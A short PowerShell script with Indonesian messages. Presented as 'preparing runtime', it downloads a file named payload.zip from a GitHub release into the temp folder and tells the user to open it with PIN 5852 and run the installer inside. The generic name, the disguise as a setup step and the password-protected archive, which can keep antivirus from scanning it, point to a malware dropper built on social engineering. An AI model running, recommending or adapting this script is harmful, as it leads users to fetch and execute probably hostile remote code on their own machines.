$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-6a.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/AgenceGlanum/peroxy-6a/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
